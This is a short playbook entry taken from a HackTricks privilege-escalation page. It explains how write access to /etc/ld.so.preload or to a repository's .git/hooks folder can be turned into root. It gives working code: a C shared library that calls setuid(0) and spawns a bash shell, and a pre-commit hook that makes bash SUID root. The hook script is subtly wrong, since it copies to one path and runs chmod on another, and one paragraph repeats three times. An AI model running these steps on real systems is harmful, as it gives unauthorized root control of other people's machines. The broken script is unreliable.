# Arbitrary File Write to Root

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A096E52FAA3186A0`
> Repository: shishirsub10/hacktricks
> Original path: linux-hardening/privilege-escalation/write-to-root.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/write-to-root.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This file behaves like LD_PRELOAD env variable but it also works in SUID binaries.\ If you can create it or modify it, you can just add a path to a library that will be loaded with each executed binary. For example: echo "/tmp/pe.so" > /etc/ld.so.preload

## Concept

This file behaves like LD_PRELOAD env variable but it also works in SUID binaries.\ If you can create it or modify it, you can just add a path to a library that will be loaded with each executed binary. For example: echo "/tmp/pe.so" > /etc/ld.so.preload

## Objective

Reproduce the documented solution for Arbitrary File Write to Root and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- /etc/ld.so.preload
- Git hooks

## Tools

file, git

## Phases

### analysis: /etc/ld.so.preload

This file behaves like LD_PRELOAD env variable but it also works in SUID binaries.\ If you can create it or modify it, you can just add a path to a library that will be loaded with each executed binary. For example: echo "/tmp/pe.so" > /etc/ld.so.preload

```c
#include 
#include 
#include 

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### analysis: Git hooks

Git hooks are scripts that are run on various events in a git repository like when a commit is created, a merge... So if a privileged script or user is performing this actions frequently and it's possible to write in the .git folder, this can be used to privesc. For example, It's possible to generate a script in a git repo in .git/hooks so it's always executed when a new commit is created: {% code overflow="wrap" %}

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/b' > pre-commit
chmod +x pre-commit
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `linux-hardening/privilege-escalation/write-to-root.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/linux-hardening/privilege-escalation/write-to-root.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
